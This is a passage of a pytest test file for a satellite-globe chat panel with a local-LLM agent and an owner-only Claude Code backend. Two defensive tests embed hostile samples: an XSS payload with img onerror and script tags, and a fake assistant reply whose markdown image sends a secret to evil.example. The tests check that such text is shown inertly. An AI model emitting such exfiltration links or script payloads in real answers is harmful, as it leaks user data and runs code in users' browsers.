      try { ok = pred(); } catch (e) { ok = false; }
      if (ok) return resolve(true);
      if (Date.now() > until) return reject(new Error('waitFor timed out: ' + pred));
      setTimeout(tick, 5);
    })();
  });
}

var calls = [];
var routes = {};
global.fetch = function (url, opts) {
  opts = opts || {};
  var method = (opts.method || 'GET').toUpperCase();
  var call = { url: url, method: method, body: opts.body ? JSON.parse(opts.body) : null };
  calls.push(call);
  var handler = routes[method + ' ' + url.replace(/^https?:\/\/[^/]+/, '')];
  if (!handler) return Promise.reject(new TypeError('no route for ' + method + ' ' + url));
  return Promise.resolve(handler(call, opts)).then(function (r) {
    return {
      ok: r.status >= 200 && r.status < 300,
      status: r.status,
      text: function () {
        return Promise.resolve(r.raw !== undefined ? r.raw : JSON.stringify(r.body));
      }
    };
  });
};
function posts() { return calls.filter(function (c) { return c.method === 'POST'; }); }

function makeCtx(over) {
  var root = new El('body');
  var rootKeys = [];
  ['keydown', 'keyup', 'keypress'].forEach(function (t) {
    root.addEventListener(t, function (e) { rootKeys.push(t + ':' + e.key); });
  });
  var mount = new El('div');
  root.appendChild(mount);
  var rec = { flights: [], selected: [], intel: [] };
  var ctx = {
    viewer: { camera: {
      flyTo: function (o) { rec.flights.push(o); },
      positionCartographic: {
        latitude: 0.5235987755982988, longitude: -1.0471975511965976, height: 9000000
      }
    } },
    satEngine: { selectedId: null, byNoradId: {
      '25544': {
        noradId: 25544, name: 'ISS (ZARYA)', lastLat: 12.5, lastLon: -40, lastAlt: 420.5
      },
      '48274': { noradId: 48274, name: 'CSS (TIANHE)', lastLat: -3, lastLon: 77, lastAlt: 385 }
    } },
    selectSatellite: function (id) { rec.selected.push(id); },
    addIntelItem: function (t) { rec.intel.push(t); },
    api: 'http://srv', isStatic: false, mount: mount
  };
  Object.keys(over || {}).forEach(function (k) { ctx[k] = over[k]; });
  return { ctx: ctx, root: root, mount: mount, rec: rec, rootKeys: rootKeys };
}
function key(el, k, extra) {
  var out = [];
  ['keydown', 'keypress', 'keyup'].forEach(function (t) {
    var ev = Object.assign({ key: k }, extra || {});
    el.dispatch(t, ev);
    out.push(ev);
  });
  return out;
}
function type(el, value) { el.value = value; }

const h = {
  El, P, input, calls, routes, posts, makeCtx, walk, all, one, text, wait, waitFor, key, type
};
Promise.resolve()
  .then(() => (async function (h) {
__BODY__
  })(h))
  .then(async (out) => {
    // Nothing the panel started may still be ticking once a scenario is over.
    await wait(40);
    const live = process.getActiveResourcesInfo()
      .filter((n) => n === 'Timeout' || n === 'Immediate');
    if (live.length) throw new Error('timers left running: ' + live.length);
    process.stdout.write(JSON.stringify(out === undefined ? null : out));
  })
  .catch((err) => { process.stderr.write(String((err && err.stack) || err)); process.exit(1); });
"""


def run_dom(body: str, data: Any = None, *, timeout: int = 20) -> Any:
    """Run an async scenario against the fake document. ``h`` carries the helpers."""
    assert NODE is not None
    proc = subprocess.run(
        [NODE, "-e", _DOM_PRELUDE.replace("__BODY__", body)],
        input=json.dumps(data),
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=timeout,
        env={**os.environ, "AGENTPANEL_JS": str(JS_PATH)},
    )
    if proc.returncode != 0:
        pytest.fail(
            f"node exited {proc.returncode}\nstderr:\n{proc.stderr}\nstdout:\n{proc.stdout}"
        )
    return json.loads(proc.stdout)


_BOOT = r"""
  const fx = h.input.fx;
  const t = h.makeCtx(h.input.ctx || {});
  h.routes['GET /agent/health'] = () => (h.input.healthRoute || fx.health_ready);
  h.routes['POST /agent/chat'] = (call) => (h.input.chatRoute || fx.success);
  P.init(t.ctx);
  const sendBtn = () => h.one(t.mount, 'agentpanel-send');
  const box = () => h.one(t.mount, 'agentpanel-input');
  const log = () => h.one(t.mount, 'agentpanel-log');
  const ask = (text) => { h.type(box(), text); h.key(box(), 'Enter'); };
  const idle = () => h.waitFor(() => !sendBtn().disabled);
"""


def _dom(scenario: str, fx: dict[str, Any], **extra: Any) -> Any:
    return run_dom(_BOOT + scenario, {"fx": fx, **extra})


def test_static_build_gets_a_one_line_note_and_no_requests() -> None:
    out = run_dom(
        """
        const t = h.makeCtx({ isStatic: true });
        P.init(t.ctx);
        await h.wait(30);
        return { text: t.mount.textContent, calls: h.calls.length,
                 inputs: h.all(t.mount, 'agentpanel-input').length };
        """,
        {},
    )
    assert "live server" in out["text"]
    assert out["calls"] == 0 and out["inputs"] == 0


def test_panel_uses_the_pages_markup_and_shows_the_health_line(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        await h.waitFor(() => !/^Checking/.test(h.text(t.mount, 'agentpanel-health')[0]));
        const panel = t.mount.children[0];
        const h3 = panel.children[0];
        const body = panel.children[1];
        const first = { cls: panel.className, h3: h3.tagName, body: body.className,
                        health: h.text(t.mount, 'agentpanel-health')[0],
                        status: h.calls[0], get: h.calls[1],
                        styles: document.head.children.length };
        h3.dispatch('click', {});  // the page's one listener opens and closes it
        return { first, collapsed: panel.classList.contains('collapsed'),
                 buttons: h.all(t.mount, 'mode-btn').length,
                 starters: h.all(t.mount, 'agentpanel-starter').length };
        """,
        fx,
    )
    assert "panel" in out["first"]["cls"].split()
    assert out["first"]["h3"] == "H3" and out["first"]["body"] == "panel-body"
    assert out["first"]["health"] == "Answers from ollama (llama3.1:8b)."
    # The assistant's status is asked first; with no such route the agent answers.
    assert out["first"]["status"] == {
        "url": "http://srv/api/assistant/status", "method": "GET", "body": None}
    assert out["first"]["get"] == {"url": "http://srv/agent/health", "method": "GET", "body": None}
    assert out["first"]["styles"] == 1
    assert out["collapsed"] is False
    assert out["buttons"] >= 2
    assert out["starters"] == len(run_js("return P.STARTERS;"))


def test_health_line_shows_the_servers_setup_hint_when_nothing_is_configured(
    fx: dict[str, Any],
) -> None:
    out = _dom(
        """
        await h.waitFor(() => h.text(t.mount, 'agentpanel-hint')[0]);
        return { health: h.text(t.mount, 'agentpanel-health')[0],
                 hint: h.text(t.mount, 'agentpanel-hint')[0] };
        """,
        fx,
        healthRoute={"status": 200, "body": fx["health_unconfigured"]["body"]},
    )
    assert out["health"] == "No language model is configured on this server."
    assert "SDA_OLLAMA_URL" in out["hint"]


def test_unreachable_health_does_not_block_the_panel() -> None:
    out = run_dom(
        """
        const t = h.makeCtx({});
        P.init(t.ctx);                       // no routes: every fetch rejects like a dead server
        await h.waitFor(() => !/^Checking/.test(h.text(t.mount, 'agentpanel-health')[0]));
        return { health: h.text(t.mount, 'agentpanel-health')[0],
                 enabled: !h.one(t.mount, 'agentpanel-send').disabled };
        """,
        {},
    )
    assert out["health"] == "The agent status could not be read from the server."
    assert out["enabled"] is True


def test_sending_shows_a_working_state_then_the_answer_tools_and_provider(
    fx: dict[str, Any],
) -> None:
    out = _dom(
        """
        ask('show me the ISS');
        const during = {
          disabled: sendBtn().disabled,
          status: h.text(t.mount, 'agentpanel-status')[0],
          cleared: box().value
        };
        await idle();
        const after = { status: h.text(t.mount, 'agentpanel-status')[0],
                        users: h.text(t.mount, 'agentpanel-user'),
                        answers: h.text(t.mount, 'agentpanel-answer'),
                        tools: h.text(t.mount, 'agentpanel-tool'),
                        meta: h.text(t.mount, 'agentpanel-meta'),
                        disclaimer: h.text(t.mount, 'agentpanel-disclaimer')[0] };
        return { during, after, post: h.posts()[0], count: h.posts().length };
        """,
        fx,
    )
    assert out["during"]["disabled"] is True
    assert out["during"]["status"].startswith("Working")
    assert out["during"]["cleared"] == ""
    assert out["count"] == 1
    post = out["post"]
    assert post["url"] == "http://srv/agent/chat"
    assert post["body"]["messages"] == [{"role": "user", "content": "show me the ISS"}]
    assert "session_id" not in post["body"]
    assert post["body"]["scene"]["camera"] == {
        "latitude_deg": 30.0, "longitude_deg": -60.0, "altitude_km": 9000.0}
    after = out["after"]
    assert after["status"] == ""
    assert after["users"] == ["show me the ISS"]
    assert after["answers"] == [fx["success"]["body"]["text"]]
    assert "list_satellites(filter=ISS, limit=5)" in after["tools"]
    assert len(after["tools"]) == 6
    assert after["meta"][0].startswith("ollama / llama3.1:8b, ")
    assert after["disclaimer"] == fx["success"]["body"]["disclaimer"]


def test_follow_up_sends_the_session_id_and_only_the_new_turn(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        ask('first'); await idle();
        ask('second'); await idle();
        return h.posts().map(function (p) { return p.body; });
        """,
        fx,
    )
    first, second = out
    assert "session_id" not in first
    assert second["session_id"] == fx["success"]["body"]["session_id"]
    assert second["messages"] == [{"role": "user", "content": "second"}]


def test_scene_carries_the_selected_satellite(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        t.ctx.satEngine.selectedId = 25544;
        ask('what is this one'); await idle();
        return h.posts()[0].body.scene;
        """,
        fx,
    )
    assert out["selected"] == [{"norad_id": ISS, "name": "ISS (ZARYA)"}]
    assert out["time_utc"].endswith("Z")


def test_client_actions_move_the_globe(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        ask('show me stuff'); await idle();
        return { selected: t.rec.selected, flights: t.rec.flights, intel: t.rec.intel,
                 chips: h.text(t.mount, 'agentpanel-action'),
                 notes: h.text(t.mount, 'agentpanel-note') };
        """,
        fx,
    )
    # ISS and Tianhe are on the globe; 99999 is not and had no coordinates.
    assert out["selected"] == [ISS, TIANHE]
    flights = out["flights"]
    assert [f["destination"] for f in flights] == [
        {"lon": -97.74, "lat": 30.27, "h": 1500000.0},      # Austin, coordinates form
        {"lon": 77.0, "lat": -3.0, "h": 1285000.0},         # Tianhe, satellite plus standoff
    ]
    assert all(f["duration"] > 0 and f["orientation"]["pitch"] < 0 for f in flights)
    assert len(out["intel"]) == 3 and all(line.startswith("Agent: ") for line in out["intel"])
    assert len(out["chips"]) == 4
    assert any("99999" in n for n in out["notes"])


def test_action_chip_replays_its_view(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        ask('x'); await idle();
        const before = t.rec.selected.length;
        h.all(t.mount, 'agentpanel-action')[0].dispatch('click', {});
        return { added: t.rec.selected.slice(before) };
        """,
        fx,
    )
    assert out["added"] == [ISS]


def test_unknown_action_types_are_ignored_without_failing(fx: dict[str, Any]) -> None:
    body = {**fx["success"]["body"], "actions": [{"type": "highlight", "ids": [1]}, None]}
    out = _dom(
        """
        ask('x'); await idle();
        return { selected: t.rec.selected, flights: t.rec.flights.length,
                 answers: h.text(t.mount, 'agentpanel-answer').length };
        """,
        fx,
        chatRoute={"status": 200, "body": body},
    )
    assert out == {"selected": [], "flights": 0, "answers": 1}


def test_a_failing_request_keeps_the_message_and_frees_the_input(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        ask('why is this broken');
        await idle();
        return { users: h.text(t.mount, 'agentpanel-user'),
                 errors: h.text(t.mount, 'agentpanel-error'),
                 enabled: !sendBtn().disabled,
                 retry: h.all(t.mount, 'agentpanel-retry').length,
                 healthReads: h.calls.filter(function (c) {
                   return c.method === 'GET' && c.url.endsWith('/agent/health'); }).length };
        """,
        fx,
        chatRoute={"status": 502, "body": fx["providers_failed_502"]["body"]},
    )
    assert out["users"] == ["why is this broken"]
    assert len(out["errors"]) == 1
    assert "The language model (ollama) could not answer that." in out["errors"][0]
    assert out["enabled"] is True and out["retry"] == 1
    assert out["healthReads"] == 2   # once at start, once to refresh the status line


def test_not_configured_503_shows_the_setup_text(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        ask('hello'); await idle();
        return {
          errors: h.text(t.mount, 'agentpanel-error'),
          hints: h.text(t.mount, 'agentpanel-hint')
        };
        """,
        fx,
        chatRoute={"status": 503, "body": fx["no_provider_503"]["body"]},
    )
    assert "no language model set up" in out["errors"][0]
    assert any("SDA_OLLAMA_URL" in hint for hint in out["hints"])


def test_retry_resends_without_a_second_copy_of_the_message(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        let attempt = 0;
        h.routes['POST /agent/chat'] = () => (++attempt === 1
          ? { status: 502, body: h.input.fx.providers_failed_502.body }
          : { status: 200, body: h.input.fx.success.body });
        ask('try me'); await idle();
        h.one(t.mount, 'agentpanel-retry').dispatch('click', {});
        await h.waitFor(() => h.posts().length === 2 && !sendBtn().disabled);
        return { users: h.text(t.mount, 'agentpanel-user'),
                 answers: h.text(t.mount, 'agentpanel-answer').length,
                 bodies: h.posts().map(function (p) { return p.body.messages[0].content; }),
                 retryLeft: h.all(t.mount, 'agentpanel-retry').length };
        """,
        fx,
    )
    assert out["users"] == ["try me"]
    assert out["bodies"] == ["try me", "try me"]
    assert out["answers"] == 1 and out["retryLeft"] == 0


def test_only_one_request_is_in_flight_at_a_time(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        let release;
        h.routes['POST /agent/chat'] = () => new Promise(function (resolve) {
          release = function () { resolve({ status: 200, body: h.input.fx.success.body }); };
        });
        ask('one');
        ask('two');                      // Enter again while busy
        // and the button, which a real browser would not even fire
        sendBtn().dispatch('click', {});
        await h.wait(30);
        const mid = { posts: h.posts().length, disabled: sendBtn().disabled };
        release();
        await idle();
        return { mid, posts: h.posts().length, users: h.text(t.mount, 'agentpanel-user') };
        """,
        fx,
    )
    assert out["mid"] == {"posts": 1, "disabled": True}
    assert out["posts"] == 1 and out["users"] == ["one"]


def test_the_client_gives_up_after_its_own_timeout_and_recovers(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        h.routes['POST /agent/chat'] = (call, opts) => new Promise(function (resolve, reject) {
          opts.signal.addEventListener('abort', function () {
            reject(Object.assign(new Error('aborted'), { name: 'AbortError' }));
          });
        });
        ask('slow one');
        await idle();
        return {
          errors: h.text(t.mount, 'agentpanel-error'),
          users: h.text(t.mount, 'agentpanel-user')
        };
        """,
        fx,
        ctx={"timeoutMs": 40},
    )
    assert out["users"] == ["slow one"]
    assert out["errors"][0].startswith("No answer after 0 s.")


def test_the_default_client_timeout_is_well_above_the_servers(fx: dict[str, Any]) -> None:
    # SDA_LLM_TIMEOUT_S defaults to 60 s per provider call; a turn is up to six calls.
    assert run_js("return P.REQUEST_TIMEOUT_MS;") >= 6 * 60 * 1000


def test_unreadable_replies_are_reported_not_thrown(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        ask('x'); await idle();
        return { errors: h.text(t.mount, 'agentpanel-error'), enabled: !sendBtn().disabled };
        """,
        fx,
        chatRoute={"status": 200, "raw": "<html>proxy page</html>"},
    )
    assert "could not read" in out["errors"][0] and out["enabled"] is True


def test_model_text_is_shown_as_text_not_markup(fx: dict[str, Any]) -> None:
    evil = "<img src=x onerror=alert(1)><script>boom()</script>"
    body = {**fx["success"]["body"], "text": evil}
    out = _dom(
        """
        ask('x'); await idle();
        const tags = [];
        h.walk(t.mount, function (e) { tags.push(e.tagName); });
        return { answers: h.text(t.mount, 'agentpanel-answer'), tags: tags };
        """,
        fx,
        chatRoute={"status": 200, "body": body},
    )
    assert out["answers"] == [evil]
    assert "IMG" not in out["tags"] and "SCRIPT" not in out["tags"]


def test_keys_typed_in_the_panel_never_reach_the_page_handler(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        h.key(box(), 'i');
        h.key(h.one(t.mount, 'agentpanel-starter'), ' ');
        const outside = new h.El('div'); t.root.appendChild(outside);
        h.key(outside, 'i');
        return { rootKeys: t.rootKeys };
        """,
        fx,
    )
    # Only the key pressed outside the panel got through (three events: down, press, up).
    assert out["rootKeys"] == ["keydown:i", "keypress:i", "keyup:i"]


def test_enter_sends_but_shift_enter_and_composition_do_not(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        h.type(box(), 'a line');
        h.key(box(), 'Enter', { shiftKey: true });
        h.key(box(), 'Enter', { isComposing: true });
        const none = h.posts().length;
        const ev = h.key(box(), 'Enter')[0];
        await idle();
        return { none, sent: h.posts().length, prevented: ev.defaultPrevented };
        """,
        fx,
    )
    assert out == {"none": 0, "sent": 1, "prevented": True}


def test_blank_input_sends_nothing(fx: dict[str, Any]) -> None:
    out = _dom("ask('   '); await h.wait(20); return h.posts().length;", fx)
    assert out == 0


def test_starter_buttons_send_their_prompt_in_one_click(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        const buttons = h.all(t.mount, 'agentpanel-starter');
        buttons[1].dispatch('click', {});
        await idle();
        return { sent: h.posts().map(p => p.body.messages[0].content),
                 prompts: P.STARTERS.map(s => s.prompt),
                 labels: buttons.map(b => b.textContent) };
        """,
        fx,
    )
    assert out["sent"] == [out["prompts"][1]]
    assert out["labels"] == [s["label"] for s in run_js("return P.STARTERS;")]


def test_focus_puts_the_cursor_in_the_input_and_opens_a_collapsed_panel(
    fx: dict[str, Any],
) -> None:
    out = _dom(
        """
        const panel = t.mount.children[0];
        panel.classList.add('collapsed');
        P.focus();
        return { focused: document.activeElement === box(),
                 open: !panel.classList.contains('collapsed') };
        """,
        fx,
    )
    assert out == {"focused": True, "open": True}


def test_new_chat_clears_the_transcript_and_the_session(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        ask('first'); await idle();
        h.one(t.mount, 'agentpanel-clear').dispatch('click', {});
        const emptied = log().children.length;
        ask('again'); await idle();
        return { emptied, second: h.posts()[1].body };
        """,
        fx,
    )
    assert out["emptied"] == 0
    assert "session_id" not in out["second"]


def test_the_globe_keeps_working_when_its_own_callbacks_throw(fx: dict[str, Any]) -> None:
    out = _dom(
        """
        t.ctx.selectSatellite = function () { throw new Error('select broke'); };
        t.ctx.addIntelItem = function () { throw new Error('feed broke'); };
        t.ctx.viewer.camera.flyTo = function () { throw new Error('camera broke'); };
        t.ctx.viewer.camera.positionCartographic = null;
        ask('x'); await idle();
        return { answers: h.text(t.mount, 'agentpanel-answer').length,
                 enabled: !sendBtn().disabled, body: h.posts()[0].body };
        """,
        fx,
    )
    assert out["answers"] == 1 and out["enabled"] is True
    assert "camera" not in out["body"]["scene"]


def test_init_survives_missing_context_pieces(fx: dict[str, Any]) -> None:
    out = run_dom(
        """
        P.init(null);
        P.init({});
        const t = h.makeCtx({
          viewer: null, satEngine: null, selectSatellite: null, addIntelItem: null
        });
        h.routes['GET /agent/health'] = () => ({ status: 200, body: h.input.health });
        P.init(t.ctx);
        await h.waitFor(() => !/^Checking/.test(h.text(t.mount, 'agentpanel-health')[0]));
        P.focus();
        return true;
        """,
        {"health": fx["health_ready"]["body"]},
    )
    assert out is True


def test_microphone_button_is_hidden_without_speech_recognition() -> None:
    out = run_dom(
        """
        const t = h.makeCtx({});
        P.init(t.ctx);
        return h.all(t.mount, 'agentpanel-mic').length;
        """,
        {},
    )
    assert out == 0


def test_microphone_button_dictates_into_the_input_when_the_browser_can() -> None:
    out = run_dom(
        """
        const made = [];
        function Recognition() { made.push(this); this.started = 0; }
        Recognition.prototype.start = function () { this.started++; };
        Recognition.prototype.stop = function () {};
        window.SpeechRecognition = Recognition;
        const t = h.makeCtx({});
        P.init(t.ctx);
        const mic = h.one(t.mount, 'agentpanel-mic');
        const box = h.one(t.mount, 'agentpanel-input');
        mic.dispatch('click', {});
        const rec = made[0];
        rec.onresult({ results: [[{ transcript: 'show the space station' }]] });
        rec.onend();
        const dictated = box.value;
        h.type(box, 'first part');
        rec.onresult({ results: [[{ transcript: 'second part' }]] });
        rec.onerror({ error: 'not-allowed' });
        return { present: !!mic, started: rec.started, dictated, value: box.value,
                 status: h.text(t.mount, 'agentpanel-status')[0] };
        """,
        {},
    )
    assert out["present"] is True and out["started"] == 1
    assert out["dictated"] == "show the space station"
    assert out["value"] == "first part second part"
    assert "Microphone" in out["status"]


# --- The owner's Claude (Task A3) --------------------------------------------
#
# Fixtures come from the real assistant route (sda.routes.assistant) on a bare
# app, with run_turn and probe replaced so no CLI runs. The owner cases override
# the owner dependencies the same way tests/test_assistant_route.py does;
# TestClient's own peer ("testclient") is refused, which gives the real refusal.

KANO = {"latitude_deg": 12.0022, "longitude_deg": 8.592, "label": "Kano, Nigeria"}
KANO_REPLY = (
    "Flying you to Kano. From my own general knowledge: Kano is one of the oldest "
    "cities in West Africa, known for its ancient walls and the Kurmi market."
)
HOSTILE_REPLY = (
    "Look ![leak](http://evil.example/p.png?d=secret) and <img src=x onerror=alert(1)> "
    "[click](http://evil.example)"
)


def _assistant_fixtures() -> dict[str, Any]:
    from sda.claudecode import OVERAGE_MESSAGE, PLAN_LIMIT_MESSAGE, PlanLimitError, Turn
    from sda.owner_gate import require_owner
    from sda.routes import assistant

    store = _demo_store()
    out: dict[str, Any] = {}
    seen: list[dict[str, Any]] = []
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(assistant, "_live_store", lambda: store)
        assistant.clear_sessions()
        app = FastAPI()
        app.include_router(assistant.router)
        stranger = TestClient(app)

        def answer(path: str, client: TestClient, **kw: Any) -> dict[str, Any]:
            res = client.request(kw.pop("method", "GET"), path, **kw)
            return {"status": res.status_code, "body": res.json()}

        mp.setattr(assistant, "probe", lambda: {"cli": True, "version": "2.1.0"})
        out["status_refused"] = answer("/api/assistant/status", stranger)
        out["chat_refused"] = answer("/api/assistant/chat", stranger, method="POST",
                                     json={"message": "hi"})

        app.dependency_overrides[require_owner] = lambda: None
        app.dependency_overrides[assistant.owner_refusal] = lambda: None
        owner = TestClient(app)
        out["status_available"] = answer("/api/assistant/status", owner)
        mp.setattr(assistant, "probe", lambda: {"cli": False, "version": ""})
        out["status_missing"] = answer("/api/assistant/status", owner)
        mp.setattr(assistant, "probe", lambda: {"cli": True, "version": "2.1.0"})

        def fake_turn(result: Any) -> None:
            def run(content: list[dict[str, Any]], **kwargs: Any) -> Any:
                seen.append({"content": content})
                if isinstance(result, Exception):
                    raise result
                return result
            mp.setattr(assistant, "run_turn", run)

        fake_turn(Turn(
            text=KANO_REPLY,
            tool_uses=[{"id": "toolu_1", "name": "mcp__vantage__fly_to", "input": dict(KANO)}],
            tool_results=[{"tool_use_id": "toolu_1", "is_error": False}],
            model="claude-haiku-4-5",
        ))
        out["kano"] = answer("/api/assistant/chat", owner, method="POST",
                             json={"message": "Take me to Kano"})
        fake_turn(Turn(text=HOSTILE_REPLY, model="claude-haiku-4-5"))
        out["hostile"] = answer("/api/assistant/chat", owner, method="POST",
                                json={"message": "hi"})
        fake_turn(PlanLimitError(PLAN_LIMIT_MESSAGE))
        out["plan_limit"] = answer("/api/assistant/chat", owner, method="POST",
                                   json={"message": "hi"})
        fake_turn(PlanLimitError(OVERAGE_MESSAGE))
        out["overage"] = answer("/api/assistant/chat", owner, method="POST",
                                json={"message": "hi"})
        assistant._turn_lock.acquire()
        try:
            out["busy"] = answer("/api/assistant/chat", owner, method="POST",
                                 json={"message": "hi"})
        finally:
            assistant._turn_lock.release()
        assistant.clear_sessions()
    out["messages"] = {"plan_limit": PLAN_LIMIT_MESSAGE, "overage": OVERAGE_MESSAGE}
    return out


@pytest.fixture(scope="module")
def afx() -> dict[str, Any]:
    return _assistant_fixtures()


_ABOOT = r"""
  const fx = h.input.afx;
  const t = h.makeCtx(h.input.ctx || {});
  h.routes['GET /api/assistant/status'] = () => (h.input.statusRoute || fx.status_available);
  h.routes['POST /api/assistant/chat'] = () => (h.input.chatRoute || fx.kano);
  h.routes['GET /agent/health'] = () => h.input.health;
  h.routes['POST /agent/chat'] = () => h.input.agentChat;
  // An offscreen canvas that records how it was drawn and says so in its data URL.
  const drawn = [];
  const make = document.createElement;
  document.createElement = function (tag) {
    if (tag !== 'canvas') return make(tag);
    const c = { width: 0, height: 0,
      getContext: function () { return { drawImage: function (src, x, y, w, hh) {
        drawn.push({ from: src.width, w: w, h: hh }); } }; },
      toDataURL: function (type, q) {
        return 'data:image/jpeg;base64,' +
          Buffer.from(c.width + 'x' + c.height + '@' + q).toString('base64'); } };
    return c;
  };
  P.init(t.ctx);
  const sendBtn = () => h.one(t.mount, 'agentpanel-send');
  const lookBtn = () => h.one(t.mount, 'agentpanel-look');
  const box = () => h.one(t.mount, 'agentpanel-input');
  const ask = (text) => { h.type(box(), text); h.key(box(), 'Enter'); };
  const idle = () => h.waitFor(() => !sendBtn().disabled);
  const ready = () => h.waitFor(() => !/^Checking/.test(h.text(t.mount, 'agentpanel-health')[0]));
"""


def _adom(scenario: str, afx: dict[str, Any], fx: dict[str, Any] | None = None,
          **extra: Any) -> Any:
    data: dict[str, Any] = {"afx": afx, **extra}
    if fx is not None:
        data.setdefault("health", fx["health_ready"])
        data.setdefault("agentChat", fx["success"])
    return run_dom(_ABOOT + scenario, data)


def test_assistant_fixtures_are_what_the_route_really_says(afx: dict[str, Any]) -> None:
    from sda.claudecode import NOT_SIGNED_IN_MESSAGE
    from sda.owner_gate import REFUSAL

    assert afx["status_available"]["body"] == {
        "available": True, "backend": "claude-code", "reason": ""}
    assert afx["status_missing"]["body"]["reason"] == NOT_SIGNED_IN_MESSAGE
    assert afx["status_refused"]["body"] == {
        "available": False, "backend": None, "reason": REFUSAL}
    assert afx["chat_refused"]["status"] == 403
    assert afx["kano"]["status"] == 200 and len(afx["kano"]["body"]["actions"]) == 1
    assert afx["plan_limit"]["status"] == 503 and afx["busy"]["status"] == 429


def test_backend_prefers_claude_code_when_available(
    afx: dict[str, Any], fx: dict[str, Any]
) -> None:
    out = _adom(
        """
        await ready();
        const before = { backend: P.backend(), title: t.mount.children[0].children[0].textContent,
                         health: h.text(t.mount, 'agentpanel-health')[0],
                         look: lookBtn().hidden };
        ask('Take me to Kano');
        await idle();
        return { before, posts: h.posts(), gets: h.calls.filter((c) => c.method === 'GET')
                   .map((c) => c.url),
                 answers: h.text(t.mount, 'agentpanel-answer'),
                 tools: h.text(t.mount, 'agentpanel-tool'),
                 actions: h.text(t.mount, 'agentpanel-action'),
                 meta: h.text(t.mount, 'agentpanel-meta'),
                 flights: t.rec.flights, intel: t.rec.intel };
        """,
        afx, fx,
        ctx={"simNow": None},
    )
    assert out["before"]["backend"] == "claude-code"
    assert out["before"]["title"] == "Claude (your plan)"
    assert "your own plan" in out["before"]["health"]
    assert out["before"]["look"] is False
    assert out["gets"] == ["http://srv/api/assistant/status"]   # the agent is never asked
    assert len(out["posts"]) == 1
    post = out["posts"][0]
    assert post["url"] == "http://srv/api/assistant/chat"
    assert post["body"]["message"] == "Take me to Kano"
    assert "session_id" not in post["body"] and "image" not in post["body"]
    assert set(post["body"]["view"]) == {
        "lat", "lon", "height_m", "heading_deg", "pitch_deg", "time_iso"}
    assert out["answers"] == [KANO_REPLY]
    assert out["tools"] == ["fly_to(latitude_deg=12.0022, longitude_deg=8.592, label=Kano, "
                            "Nigeria)"]
    assert out["actions"] == ["Fly to Kano, Nigeria (12.0022, 8.592)"]
    assert out["meta"][0].startswith("Claude Code / claude-haiku-4-5, ")
    assert len(out["flights"]) == 1
    assert out["flights"][0]["destination"]["lat"] == 12.0022
    assert out["intel"] == ["Claude: Fly to Kano, Nigeria (12.0022, 8.592)"]


def test_follow_up_to_claude_reuses_its_session(afx: dict[str, Any]) -> None:
    out = _adom(
        """
        await ready();
        ask('one'); await idle();
        ask('two'); await idle();
        return h.posts().map((p) => p.body);
        """,
        afx,
    )
    assert "session_id" not in out[0]
    assert out[1]["session_id"] == afx["kano"]["body"]["session_id"]
    assert out[1]["message"] == "two"


def test_owner_without_claude_code_keeps_the_agent_and_says_why(
    afx: dict[str, Any], fx: dict[str, Any]
) -> None:
    from sda.claudecode import NOT_SIGNED_IN_MESSAGE

    out = _adom(
        """
        await ready();
        ask('show me the ISS'); await idle();
        return { backend: P.backend(), note: h.text(t.mount, 'agentpanel-claude-note')[0],
                 title: t.mount.children[0].children[0].textContent,
                 health: h.text(t.mount, 'agentpanel-health')[0],
                 look: lookBtn().hidden, url: h.posts()[0].url };
        """,
        afx, fx,
        statusRoute=afx["status_missing"],
    )
    assert out["backend"] == "agent"
    assert NOT_SIGNED_IN_MESSAGE in out["note"]
    assert out["title"] == "Agent"
    assert out["health"] == "Answers from ollama (llama3.1:8b)."
    assert out["look"] is True
    assert out["url"] == "http://srv/agent/chat"


def test_anyone_but_the_owner_sees_the_refusal_and_no_chat_box(
    afx: dict[str, Any], fx: dict[str, Any]
) -> None:
    from sda.owner_gate import REFUSAL

    out = _adom(
        """
        await ready();
        ask('let me use your Claude');
        await h.wait(30);
        const hidden = ['agentpanel-input', 'agentpanel-send', 'agentpanel-log',
                        'agentpanel-starters'].map((c) => h.one(t.mount, c).parentNode.hidden ||
                                                          h.one(t.mount, c).hidden);
        return { backend: P.backend(), health: h.text(t.mount, 'agentpanel-health')[0],
                 hidden, posts: h.posts().length,
                 gets: h.calls.map((c) => c.url), focus: P.focus() };
        """,
        afx, fx,
        statusRoute=afx["status_refused"],
    )
    assert out["backend"] == "none"
    assert out["health"] == REFUSAL
    assert all(out["hidden"])
    assert out["posts"] == 0
    assert out["gets"] == ["http://srv/api/assistant/status"]
    assert out["focus"] is False


def test_static_build_never_calls_assistant() -> None:
    out = run_dom(
        """
        const t = h.makeCtx({ isStatic: true });
        P.init(t.ctx);
        await h.wait(30);
        return { calls: h.calls.length, backend: P.backend(), snap: P.snapshot(),
                 view: P.viewContext() };
        """,
        {},
    )
    assert out == {"calls": 0, "backend": "none", "snap": "", "view": None}


def test_view_context_fields() -> None:
    pure = run_js(
        """
        return [
          P.buildViewContext({ camera: { latitude: 12.0022 * Math.PI / 180,
                                         longitude: 8.592 * Math.PI / 180, height: 25000.04 },
                               heading: -Math.PI / 2, pitch: -Math.PI / 4,
                               time: new Date('2026-11-23T12:00:00Z') }),
          P.buildViewContext({ camera: null }),
          P.buildViewContext({ camera: { latitude: 0, longitude: 3.5 * Math.PI, height: 1 } })
        ];
        """
    )
    assert pure[0] == {"lat": 12.0022, "lon": 8.592, "height_m": 25000.0,
                       "heading_deg": 270.0, "pitch_deg": -45.0,
                       "time_iso": "2026-11-23T12:00:00.000Z"}
    assert pure[1] is None
    assert -180 <= pure[2]["lon"] <= 180 and pure[2]["pitch_deg"] == -90.0

    live = run_dom(
        """
        const t = h.makeCtx({ simNow: function () { return new Date('2030-01-02T03:04:05Z'); } });
        t.ctx.viewer.camera.heading = Math.PI;
